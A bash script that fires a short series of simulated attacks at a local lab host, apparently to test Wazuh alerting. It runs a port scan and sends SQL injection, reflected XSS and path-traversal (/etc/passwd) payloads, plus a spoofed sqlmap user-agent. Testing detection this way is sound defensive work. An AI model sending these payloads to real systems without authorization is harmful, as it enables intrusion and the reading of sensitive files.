#!/usr/bin/env bash
# =============================================================================
# Lab Attack Simulation Script (FOR ISOLATED LOCAL LAB USE ONLY!)
# Usage: ./run_lab_attacks.sh <VICTIM_IP> [WEB_PORT]
# Example: ./run_lab_attacks.sh 127.0.0.1 13000
# =============================================================================

set -e

TARGET_IP="${1:-127.0.0.1}"
WEB_PORT="${2:-13000}"

echo "[*] Running isolated lab attack scenarios against ${TARGET_IP}:${WEB_PORT}"

echo "[1/5] Port Scan (MITRE T1046)..."
if command -v nmap >/dev/null 2>&1; then
  nmap -sT -p 22,80,443,3000,8000,13000 "${TARGET_IP}" >/dev/null || true
else
  echo "  -> nmap not installed, skipping."
fi

echo "[2/5] HTTP SQL Injection Payload (MITRE T1190)..."
curl -s -o /dev/null "http://${TARGET_IP}:${WEB_PORT}/rest/products/search?q=1%27%20UNION%20SELECT%201,2,3--" || true

echo "[3/5] HTTP Reflected XSS Payload (MITRE T1190)..."
curl -s -o /dev/null "http://${TARGET_IP}:${WEB_PORT}/?q=%3Cscript%3Ealert(1)%3C/script%3E" || true

echo "[4/5] Path Traversal / LFI Payload (MITRE T1083)..."
curl -s -o /dev/null "http://${TARGET_IP}:${WEB_PORT}/ftp/../../../../etc/passwd" || true

echo "[5/5] Automated Scanner User-Agent (MITRE T1595)..."
curl -s -o /dev/null -A "sqlmap/1.8" "http://${TARGET_IP}:${WEB_PORT}/" || true

echo "[+] Lab attack simulation finished. Check Wazuh Dashboard & AI Triage /alerts."
